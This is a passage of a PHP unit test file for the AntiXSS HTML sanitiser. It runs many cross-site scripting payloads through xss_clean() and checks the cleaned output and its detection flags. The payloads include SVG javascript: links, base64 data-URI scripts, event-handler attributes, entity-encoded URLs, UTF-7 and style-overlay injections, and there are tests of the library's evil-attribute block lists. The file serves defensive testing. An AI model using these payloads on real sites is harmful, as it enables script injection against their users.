            '<svg id="rectangle" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"width="100" height="100"><a xlink:href="javascript:alert(location)"><rect x="0" y="0" width="100" height="100" /></a></svg>'                                                                                                                                                                                                                                                                                                                                                             => '&lt;svg id="rectangle" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"width="100" height="100"&gt;<a href=""><rect x="0" y="0" width="100" height="100" /></a>&lt;/svg&gt;',
            '<svg><use xlink:href="data:image/svg+xml;base64,PHN2ZyBpZD0icmVjdGFuZ2xlIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hsaW5rIiAgICB3aWR0aD0iMTAwIiBoZWlnaHQ9IjEwMCI+PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg0KIDxmb3JlaWduT2JqZWN0IHdpZHRoPSIxMDAiIGhlaWdodD0iNTAiDQogICAgICAgICAgICAgICAgICAgcmVxdWlyZWRFeHRlbnNpb25zPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hodG1sIj4NCgk8ZW1iZWQgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzE5OTkveGh0bWwiIHNyYz0iamF2YXNjcmlwdDphbGVydChsb2NhdGlvbikiIC8+DQogICAgPC9mb3JlaWduT2JqZWN0Pg0KPC9zdmc+#rectangle" /></svg>' => '&lt;svg&gt;<use  />&lt;/svg&gt;',
            '
            <!DOCTYPE html>
            <html onAttribute="bar">
            <body onload    =load"myFunction()" id="">
            
            <h1 onload="test" >Hello World!</h1>
            
            <script>
            function myFunction() {
                alert("Page is loaded");
            }
            </script>
            
            </body>
            </html>
            ' => '
            &lt;!DOCTYPE html>
            &lt;html &gt;
            &lt;body  id=""&gt;
            
            <h1  >Hello World!</h1>
            
            
            
            &lt;/body&gt;
            &lt;/html&gt;
            ',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testJavaScriptCleaning()
    {
        // http://cpansearch.perl.org/src/KURIANJA/HTML-Defang-1.02/t/02_xss.t

        $testArray = [
            '<img FSCommand="someFunction()">',
            '<img onAbort="someFunction()">',
            '<img onActivate="someFunction()">',
            '<img onAfterPrint="someFunction()">',
            '<img onAfterUpdate="someFunction()">',
            '<img onBeforeActivate="someFunction()">',
            '<img onBeforeCopy="someFunction()">',
            '<img onBeforeCut="someFunction()">',
            '<img onBeforeDeactivate="someFunction()">',
            '<img onBeforeEditFocus="someFunction()">',
            '<img onBeforePaste="someFunction()">',
            '<img onBeforePrint="someFunction()">',
            '<img onBeforeUnload="someFunction()">',
            '<img onBegin="someFunction()">',
            '<img onBlur="someFunction()">',
            '<img onBounce="someFunction()">',
            '<img onCellChange="someFunction()">',
            '<img onChange="someFunction()">',
            '<img onClick="someFunction()">',
            '<img onContextMenu="someFunction()">',
            '<img onControlSelect="someFunction()">',
            '<img onCopy="someFunction()">',
            '<img onCut="someFunction()">',
            '<img onDataAvailable="someFunction()">',
            '<img onDataSetChanged="someFunction()">',
            '<img onDataSetComplete="someFunction()">',
            '<img onDblClick="someFunction()">',
            '<img onDeactivate="someFunction()">',
            '<img onDrag="someFunction()">',
            '<img onDragEnd="someFunction()">',
            '<img onDragLeave="someFunction()">',
            '<img onDragEnter="someFunction()">',
            '<img onDragOver="someFunction()">',
            '<img onDragDrop="someFunction()">',
            '<img onDrop="someFunction()">',
            '<img onEnd="someFunction()">',
            '<img onError="someFunction()">',
            '<img onErrorUpdate="someFunction()">',
            '<img onFilterChange="someFunction()">',
            '<img onFinish="someFunction()">',
            '<img onFocus="someFunction()">',
            '<img onFocusIn="someFunction()">',
            '<img onFocusOut="someFunction()">',
            '<img onHelp="someFunction()">',
            '<img onKeyDown="someFunction()">',
            '<img onKeyPress="someFunction()">',
            '<img onKeyUp="someFunction()">',
            '<img onLayoutComplete="someFunction()">',
            '<img onLoad="someFunction()">',
            '<img onLoseCapture="someFunction()">',
            '<img onMediaComplete="someFunction()">',
            '<img onMediaError="someFunction()">',
            '<img onMouseDown="someFunction()">',
            '<img onMouseEnter="someFunction()">',
            '<img onMouseLeave="someFunction()">',
            '<img onMouseMove="someFunction()">',
            '<img onMouseOut="someFunction()">',
            '<img onMouseOver="someFunction()">',
            '<img onMouseUp="someFunction()">',
            '<img onMouseWheel="someFunction()">',
            '<img onMove="someFunction()">',
            '<img onMoveEnd="someFunction()">',
            '<img onMoveStart="someFunction()">',
            '<img onOutOfSync="someFunction()">',
            '<img onPaste="someFunction()">',
            '<img onPause="someFunction()">',
            '<img onProgress="someFunction()">',
            '<img onPropertyChange="someFunction()">',
            '<img onReadyStateChange="someFunction()">',
            '<img onRepeat="someFunction()">',
            '<img onReset="someFunction()">',
            '<img onResize="someFunction()">',
            '<img onResizeEnd="someFunction()">',
            '<img onResizeStart="someFunction()">',
            '<img onResume="someFunction()">',
            '<img onReverse="someFunction()">',
            '<img onRowsEnter="someFunction()">',
            '<img onRowExit="someFunction()">',
            '<img onRowDelete="someFunction()">',
            '<img onRowInserted="someFunction()">',
            '<img onScroll="someFunction()">',
            '<img onSeek="someFunction()">',
            '<img onSelect="someFunction()">',
            '<img onSelectionChange="someFunction()">',
            '<img onSelectStart="someFunction()">',
            '<img onStart="someFunction()">',
            '<img onStop="someFunction()">',
            '<img onSyncRestored="someFunction()">',
            '<img onSubmit="someFunction()">',
            '<img onTimeError="someFunction()">',
            '<img onTrackChange="someFunction()">',
            '<img onUnload="someFunction()">',
            '<img onURLFlip="someFunction()">',
            '<img seekSegmentTime="someFunction()">',
        ];

        foreach ($testArray as $test) {
            static::assertSame('<img >', (new AntiXSS())->xss_clean($test));
        }

        $testString = 'http://www.buick.com/encore-luxury-small-crossover/build-your-own.html ?x-zipcode=\';\u006F\u006E\u0065rror=\u0063onfirm;throw\'XSSposed';
        $resultString = 'http://www.buick.com/encore-luxury-small-crossover/build-your-own.html ?x-zipcode=\';=confirm;throw\'XSSposed';
        static::assertSame($resultString, (new AntiXSS())->xss_clean($testString));

        $testString = '<img src="http://moelleken.org/test.png" alt="bar" title="foo">';
        static::assertSame('<img src="http://moelleken.org/test.png" alt="bar" title="foo">', (new AntiXSS())->xss_clean($testString));

        $testString = '<img src=www.example.com/smiley.gif >';
        static::assertSame('<img src=www.example.com/smiley.gif >', (new AntiXSS())->xss_clean($testString));

        $testString = '<img src="www.example.com/smiley.gif" >';
        static::assertSame('<img src="www.example.com/smiley.gif" >', (new AntiXSS())->xss_clean($testString));

        $testString = '<img src=\'www.example.com/smiley.gif\' >';
        static::assertSame('<img src=\'www.example.com/smiley.gif\' >', (new AntiXSS())->xss_clean($testString));

        $testString = '<img src="http://moelleken.org/test.png" alt="bar" title="javascript:alert(\'XSS\');">';
        static::assertSame('<img src="http://moelleken.org/test.png" alt="bar" title="(\'XSS\');">', (new AntiXSS())->xss_clean($testString));

        $testString = '<img src="<?php echo "http://moelleken.org/test.png" ?>" alt="bar" title="foo">';
        static::assertSame('<img src="">" alt="bar" title="foo">', (new AntiXSS())->xss_clean($testString));

        $testString = '<img src="<?php echo "http://moelleken.org/test.png" ?>" alt="bar" title="javascript:alert(\'XSS\');">';
        static::assertSame('<img src="">" alt="bar" title="(\'XSS\');">', (new AntiXSS())->xss_clean($testString));

        $testString = '<img/src/onerror=alert(1)>';
        static::assertSame('<img/>', (new AntiXSS())->xss_clean($testString));
    }
    
    public function testAddRemoveRegex()
    {
        $antiXss = new AntiXSS();

        $testString = '<a href="http://google.com/Document.aspx" title="javascript:alert&#40;\'XSS\'&#41;;">';
        static::assertSame('<a href="http://google.com/Document.aspx" title="(\'XSS\');">', $antiXss->xss_clean($testString));
        
        $antiXss->removeNeverAllowedJsCallbackRegex(['\(?document\)?\.']);
        $antiXss->removeNeverAllowedCallStrings(['javascript']);
        $testString = '<a href="http://google.com/Document.aspx" title="javascript:alert&#40;\'XSS\'&#41;;">';
        static::assertSame('<a href="http://google.com/Document.aspx" title="javascript:alert&#40;\'XSS\'&#41;;">', $antiXss->xss_clean($testString));

        $antiXss->addNeverAllowedJsCallbackRegex(['\(?document\)?\.']);
        $antiXss->addNeverAllowedCallStrings(['javascript']);
        $testString = '<a href="http://google.com/Document.aspx" title="javascript:alert&#40;\'XSS\'&#41;;">';
        static::assertSame('<a href="http://google.com/Document.aspx" title="(\'XSS\');">', $antiXss->xss_clean($testString));
    }

    public function testXssUrlDecode()
    {
        $testArray = [
            '<scri + pt>'     => '',
            '<scri   pt>'     => '',
            '<scri\'   \'pt>' => '',
            '<scri\' + \'pt>' => '',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), $before);
        }
    }

    public function testXssCleanEntityDoubleEncoded()
    {
        $testArray = [
            '<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041>'                                                                                                                                                                                                    => '<IMG SRC="">',
            '<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>'                                                                                                                                                                                                                                                                                                => '<IMG SRC="">',
            "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                 => '<IMG SRC="">',
            '<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>'                                                                                                                                                                                                                                                                                     => '<IMG SRC="">',
            '<a href="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere</a>' => '<a href="">Clickhere</a>',
            '<a href="http://%77%77%77%2E%67%6F%6F%67%6C%65%2E%63%6F%6D">Google</a>'                                                                                                                                                                                                                                                                                                                                                       => '<a href="http://%77%77%77%2E%67%6F%6F%67%6C%65%2E%63%6F%6D">Google</a>', // no-xss (http://www.google.com)
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), $before);
        }
    }

    public function testInvalidUtf7SequenceIsIgnored()
    {
        $antiXss = new AntiXSS();

        static::assertSame('+foo-', $antiXss->xss_clean('+foo-'));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testShortInvalidUtf7SequenceIsIgnored()
    {
        $antiXss = new AntiXSS();

        static::assertSame('+A-', $antiXss->xss_clean('+A-'));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testUtf7SequenceWithMixedBytesIsDecodedSafely()
    {
        $antiXss = new AntiXSS();

        static::assertSame('&lt;"', $antiXss->xss_clean('+ADwAIgA-'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testXssCleanJsImgRemoval()
    {
        $input = '<img src="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere';
        static::assertSame('<img src="">Clickhere', (new AntiXSS())->xss_clean($input), $input);
    }

    public function testXssCleanJsARemoval()
    {
        $input = '<a src="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere';
        static::assertSame('<a src="">Clickhere', (new AntiXSS())->xss_clean($input), $input);
    }

    public function testXssCleanJsDivRemoval()
    {
        $input = '<div test="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere';
        static::assertSame('<div test="(1)">Clickhere', (new AntiXSS())->xss_clean($input), $input);

        $input = '<div test="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere</div>';
        static::assertSame('<div test="(1)">Clickhere</div>', (new AntiXSS())->xss_clean($input), $input);

        $input = '<div onClick="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere</div>';
        static::assertSame('<div >Clickhere</div>', (new AntiXSS())->xss_clean($input), $input);

        $input = '<div onClick="&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49">Clickhere';
        static::assertSame('<div >Clickhere', (new AntiXSS())->xss_clean($input), $input);

        $input = '<div onClick=&#38&#35&#49&#48&#54&#38&#35&#57&#55&#38&#35&#49&#49&#56&#38&#35&#57&#55&#38&#35&#49&#49&#53&#38&#35&#57&#57&#38&#35&#49&#49&#52&#38&#35&#49&#48&#53&#38&#35&#49&#49&#50&#38&#35&#49&#49&#54&#38&#35&#53&#56&#38&#35&#57&#57&#38&#35&#49&#49&#49&#38&#35&#49&#49&#48&#38&#35&#49&#48&#50&#38&#35&#49&#48&#53&#38&#35&#49&#49&#52&#38&#35&#49&#48&#57&#38&#35&#52&#48&#38&#35&#52&#57&#38&#35&#52&#49>Clickhere';
        static::assertSame('<div >Clickhere', (new AntiXSS())->xss_clean($input), $input);
    }

    public function testNaughtyHtmlPlusEvilAttributes()
    {
        static::assertSame('&lt;svg&lt;img &gt; src="x" ="location=/javascript/.source+/:alert/.source+/(1)/.source">', (new AntiXSS())->xss_clean('<svg<img > src="x" onerror="location=/javascript/.source+/:alert/.source+/(1)/.source">'));
    }

    public function testXssCleanSanitizeNaughtyHtml()
    {
        static::assertSame('&lt;unclosedTag', (new AntiXSS())->xss_clean('<unclosedTag'));
        static::assertSame('&lt;blink&gt;', (new AntiXSS())->xss_clean('<blink>'));
        static::assertSame('<fubar>', (new AntiXSS())->xss_clean('<fubar>'));
        // INFO: for the browser the tag ends behind '<svg=""' (an attribute name that starts with "<")
        static::assertSame('<img svg=""> src="x">', (new AntiXSS())->xss_clean('<img <svg=""> src="x">'));
        static::assertSame('<img src="b on=">on=">"x ="alert&#40;1&#41;">', (new AntiXSS())->xss_clean('<img src="b on="<x">on=">"x onerror="alert(1)">'));
    }

    public function testXssCleanRegressionForIssueExamples()
    {
        $antiXss = new AntiXSS();

        // Preserve original spacing for plain text input.
        static::assertSame('Hello, i try to  your site', $antiXss->xss_clean('Hello, i try to  your site'));
        static::assertSame('<img>', $antiXss->xss_clean('<img>'));
        static::assertSame('<a>CLICK</a>', $antiXss->xss_clean('<a>CLICK</a>'));
        // Regression: keep unclosed anchor input stable (avoid rewriting into balanced tags).
        static::assertSame('<a>CLICK   ', $antiXss->xss_clean('<a>CLICK   '));
    }
    
    /**
     * @dataProvider _dataForXssCleanSanitizeNaughtyJavascript
     */
    #[DataProvider('_dataForXssCleanSanitizeNaughtyJavascript')]
    public function testXssCleanSanitizeNaughtyJavascript(string $contentToFilter, bool $expectedFindXss)
    {
        foreach (self::_dataForXssCleanSanitizeNaughtyJavascript() as $name => $case) {
            [$contentToFilter, $expectedFindXss] = $case;

            // Arrange
            $antiXSS = new AntiXSS();

            // Act
            $antiXSS->xss_clean($contentToFilter);

            $result = $antiXSS->isXssFound();

            // Assert
            if ($expectedFindXss) {
                self::assertTrue($result, 'testing (' . $name . '): ' . $contentToFilter);
            } else {
                self::assertFalse($result, 'testing (' . $name . '): ' . $contentToFilter);
            }
        }
    }

    public static function _dataForXssCleanSanitizeNaughtyJavascript(): array
    {
        return [
            // no XSS
            'valid string without JS XSS #1' => ['schonende', false],
            'valid string without JS XSS #2' => ['<p>Montagehilfe - Montageprofile(n) - <strong>Dachankern</strong> - Bedienungsanleitung</p>', false],
            'valid string without JS XSS #3' => ['<p>Montagehilfe - Montagepronend - Dachankern - Bedienungsanleitung</p>', false],
            'valid string without JS XSS #4' => ['"Soddisfal\'EnEV al 100%"', false],
            'valid string without JS XSS #5' => ['data:', false],
            'valid string without JS XSS #6' => ['some plain text with data: token', false],
            // find XSS
            'valid string with JS XSS #1' => ['<p>Montagehilfe - Montagepro file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #2' => ['<p>Montagehilfe - Montagepro;file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #3' => ['<p>Montagehilfe - Montagepro]file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #4' => ['<p>Montagehilfe - Montagepro.file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #5' => ['<p>Montagehilfe - Montagepro#file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #6' => ['<p>Montagehilfe - Montagepro>file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #7' => ['<p>Montagehilfe - Montagepro"file(n) - Dachankern - Bedienungsanleitung</p>', true],
            'valid string with JS XSS #8' => ['Hello, i try to <script>alert(\'Hack\');</script> your site', true],
        ];
    }

    /**
     * @dataProvider _dataForXssXssCleanNeverAllowedAfterwards
     */
    #[DataProvider('_dataForXssXssCleanNeverAllowedAfterwards')]
    public function testXssCleanNeverAllowedAfterwards(string $contentToFilter, bool $expectedFindXss)
    {
        foreach (self::_dataForXssXssCleanNeverAllowedAfterwards() as $name => $case) {
            [$contentToFilter, $expectedFindXss] = $case;

            // Arrange
            $antiXSS = new AntiXSS();

            // Act
            $antiXSS->xss_clean($contentToFilter);

            $result = $antiXSS->isXssFound();

            // Assert
            if ($expectedFindXss) {
                self::assertTrue($result, 'testing (' . $name . '): ' . $contentToFilter);
            } else {
                self::assertFalse($result, 'testing (' . $name . '): ' . $contentToFilter);
            }
        }
    }

    public static function _dataForXssXssCleanNeverAllowedAfterwards(): array
    {
        return [
            'valid string without attribute XSS #5' => ['<p>onend</p>', false],
            'todo?: valid string without attribute XSS #6' => ['onend', true],
            'todo?: valid string without attribute XSS #7' => [' onend ', true],
        ];
    }

    /**
     * @dataProvider provideBuiltInNeverAllowedStringsAfterwards
     */
    #[DataProvider('provideBuiltInNeverAllowedStringsAfterwards')]
    public function testBuiltInNeverAllowedStringsAfterwardsAreRemoved(string $string): void
    {
        $antiXss = new AntiXSS();
        $antiXss->setReplacement('[removed]');

        static::assertSame('[removed]', $antiXss->xss_clean($string), 'testing: ' . $string);
    }

    public static function provideBuiltInNeverAllowedStringsAfterwards(): array
    {
        $tests = [];

        foreach (self::antiXssPrivateStringList('_never_allowed_str_afterwards') as $string) {
            $tests[$string] = [$string];
        }

        return $tests;
    }

    /**
     * @dataProvider provideBuiltInNaughtyJavascriptPatterns
     */
    #[DataProvider('provideBuiltInNaughtyJavascriptPatterns')]
    public function testBuiltInNaughtyJavascriptPatternsAreCovered(string $pattern, bool $expectedWithWhitespace): void
    {
        $withoutWhitespace = new AntiXSS();
        $withoutWhitespace->xss_clean('<p>' . $pattern . '(1)</p>');

        static::assertTrue($withoutWhitespace->isXssFound(), 'testing immediate parentheses: ' . $pattern);

        $withWhitespace = new AntiXSS();
        $withWhitespace->xss_clean('<p>' . $pattern . ' (1)</p>');

        if ($expectedWithWhitespace) {
            static::assertTrue($withWhitespace->isXssFound(), 'testing optional whitespace: ' . $pattern);
        } else {
            static::assertFalse($withWhitespace->isXssFound(), 'testing whitespace boundary: ' . $pattern);
        }
    }

    public static function provideBuiltInNaughtyJavascriptPatterns(): array
    {
        $tests = [];

        foreach (self::antiXssPrivateStringList('_naughty_javascript_patterns') as $pattern) {
            $tests[$pattern . ' / optional whitespace'] = [$pattern, true];
        }

        foreach (self::antiXssPrivateStringList('_naughty_javascript_patterns_strict') as $pattern) {
            $tests[$pattern . ' / immediate parentheses only'] = [$pattern, $pattern === 'expression'];
        }

        return $tests;
    }

    /**
     * @dataProvider provideBuiltInEvilAttributes
     */
    #[DataProvider('provideBuiltInEvilAttributes')]
    public function testBuiltInEvilAttributesAreRemoved(string $attribute): void
    {
        static::assertSame(
            '<foo >ok</foo>',
            (new AntiXSS())->xss_clean('<foo ' . $attribute . '="alert(1)">ok</foo>'),
            'testing lowercase attribute: ' . $attribute
        );

        static::assertSame(
            '<foo >ok</foo>',
            (new AntiXSS())->xss_clean('<foo ' . \strtoupper($attribute) . '="alert(1)">ok</foo>'),
            'testing uppercase attribute: ' . $attribute
        );
    }

    public static function provideBuiltInEvilAttributes(): array
    {
        $tests = [];

        foreach (self::antiXssPrivateStringList('_evil_attributes_regex') as $attribute) {
            $tests[$attribute] = [$attribute];
        }

        return $tests;
    }

    public function testEvilAttributesAfterGreaterThanSignInQuotedValueAreRemoved()
    {
        // INFO: a ">" inside of a quoted attribute value does not end the tag, so the attributes after it are
        //       still attributes of this tag, e.g. a "style" for a full-page overlay
        $testArray = [
            '<a href="https://moelleken.org/"><p title=">" style="position:fixed;inset:0;z-index:99999">x</p></a>' => '<a href="https://moelleken.org/"><p title=">" >x</p></a>',
            '<p title=\'a>b\' class="c" STYLE = \'position:fixed\'>x</p>'                                           => '<p title=\'a>b\' class="c" >x</p>',
            '<p title=">" style=position:fixed;inset:0>x</p>'                                                       => '<p title=">" >x</p>',
            '<p title=">"style="position:fixed">x</p>'                                                              => '<p title=">">x</p>',
            '<p title=">" style="position:fixed" onfoo=1 style=\'inset:0\'>x</p>'                                   => '<p title=">"   >x</p>',
            '<a 1=">" href="https://moelleken.org/" style="position:fixed;inset:0">x</a>'                           => '<a 1=">" href="https://moelleken.org/">x</a>',
            '<img 1=">" src="https://moelleken.org/x.png" style="position:fixed;inset:0">'                          => '<img 1=">" src="https://moelleken.org/x.png" >',
            '<template title=">" shadowrootmode="open"><h1>x</h1></template>'                                       => '<template title=">" ><h1>x</h1></template>',
            // without a closing quote: up to the next whitespace or ">", like without the ">" in the value before
            '<p title=">" style="position:fixed; inset:0>x</p>'                                                     => '<p title=">"  inset:0>x</p>',
            '<p title="-" style="position:fixed; inset:0>x</p>'                                                     => '<p title="-"  inset:0>x</p>',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        foreach (self::antiXssPrivateStringList('_evil_attributes_regex') as $attribute) {
            foreach ([$attribute, \strtoupper($attribute)] as $name) {
                $antiXss = new AntiXSS();
                static::assertSame('<foo title=">" >ok</foo>', $antiXss->xss_clean('<foo title=">" ' . $name . '="x">ok</foo>'), 'testing: ' . $name);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $name);
            }
        }

        // more attributes than the scan collects: the fallback removes them, too
        $antiXss = new AntiXSS();
        static::assertSame(
            \str_repeat('<p title=">" >', 10002),
            $antiXss->xss_clean(\str_repeat('<p title=">" style="top:0">', 10002))
        );
        static::assertTrue($antiXss->isXssFound());

        // text, attribute values and attributes without a value are kept
        $testArray = [
            '<p title="a > b">the writing style = terse</p>',
            '<p title=">" lang="en">style="position:fixed"</p>',
            '<p title="> style=position:fixed">x</p>',
            '<p title=">" style>x</p>',
        ];

        foreach ($testArray as $harmless) {
            $antiXss = new AntiXSS();
            static::assertSame($harmless, $antiXss->xss_clean($harmless));
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $harmless);
        }

        // "removeEvilAttributes()" / "addEvilAttributes()" are used for these attributes, too
        $antiXss = (new AntiXSS())->removeEvilAttributes(['style']);
        static::assertSame('<p title=">" style="color:red" >x</p>', $antiXss->xss_clean('<p title=">" style="color:red" shadowrootmode="open">x</p>'));

        $antiXss = (new AntiXSS())->addEvilAttributes(['data-foo']);
        static::assertSame('<p title=">" >x</p>', $antiXss->xss_clean('<p title=">" DATA-FOO="1">x</p>'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testQuotedGreaterThanUsesCurrentAttributeSettingsOnEachCall()
    {
        $antiXss = new AntiXSS();
        $input = '<p title=">" DATA-FOO="1">x</p>';

        static::assertSame($input, $antiXss->xss_clean($input));
        static::assertFalse($antiXss->isXssFound());

        $antiXss->addEvilAttributes(['data-foo']);
        static::assertSame('<p title=">" >x</p>', $antiXss->xss_clean($input));
        static::assertTrue($antiXss->isXssFound());

        $antiXss->removeEvilAttributes(['data-foo']);
        static::assertSame($input, $antiXss->xss_clean($input));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testQuotedGreaterThanInNestedArrayPreservesDetectionAcrossSiblings()
    {
        $antiXss = new AntiXSS();
        $safe = '<p title=">" lang="en">style="position:fixed"</p>';
        $input = [
            'content' => ['<p title=">" style=position:fixed;inset:0>x</p>', $safe],
            'footer'  => $safe,
        ];
        $expected = $input;
        $expected['content'][0] = '<p title=">" >x</p>';

        static::assertSame($expected, $antiXss->xss_clean($input));
        static::assertTrue($antiXss->isXssFound());

        static::assertSame($expected, $antiXss->xss_clean($expected));
        static::assertFalse($antiXss->isXssFound());
    }

    /**
     * @return string[]
     */
    private static function antiXssPrivateStringList(string $propertyName): array
    {
        $reflection = new \ReflectionClass(AntiXSS::class);
        $property = $reflection->getProperty($propertyName);
        $property->setAccessible(true);

        return $property->getValue(new AntiXSS());
    }
    
    public function testXssCleanSanitizeNaughtyHtmlAttributes()
    {
        static::assertSame('="bar"', (new AntiXSS())->xss_clean('onAttribute="bar"'));
        static::assertSame('<foo >', (new AntiXSS())->xss_clean('<foo onAttribute="bar">'));
        static::assertSame('<foo >', (new AntiXSS())->xss_clean('<foo onAttributeNoQuotes=bar>'));
        static::assertSame('<foo >', (new AntiXSS())->xss_clean('<foo onAttributeWithSpaces = bar>'));
        static::assertSame('<foo prefixOnAttribute="bar">', (new AntiXSS())->xss_clean('<foo prefixOnAttribute="bar">'));
        static::assertSame('<foo>onOutsideOfTag=test</foo>', (new AntiXSS())->xss_clean('<foo>onOutsideOfTag=test</foo>'));
        static::assertSame('onNoTagAtAll = true', (new AntiXSS())->xss_clean('onNoTagAtAll = true'));
        static::assertSame('<foo bar=">" baz=\'>\' >', (new AntiXSS())->xss_clean('<foo bar=">" baz=\'>\' onAfterGreaterThan="quotes">'));
        static::assertSame('<foo bar=">" baz=\'>\' >', (new AntiXSS())->xss_clean('<foo bar=">" baz=\'>\' onAfterGreaterThan=noQuotes>'));
        static::assertSame('<img src="x" on=""> on=&lt;svg&gt; =alert&#40;1&#41;>', (new AntiXSS())->xss_clean('<img src="x" on=""> on=<svg> onerror=alert(1)>'));
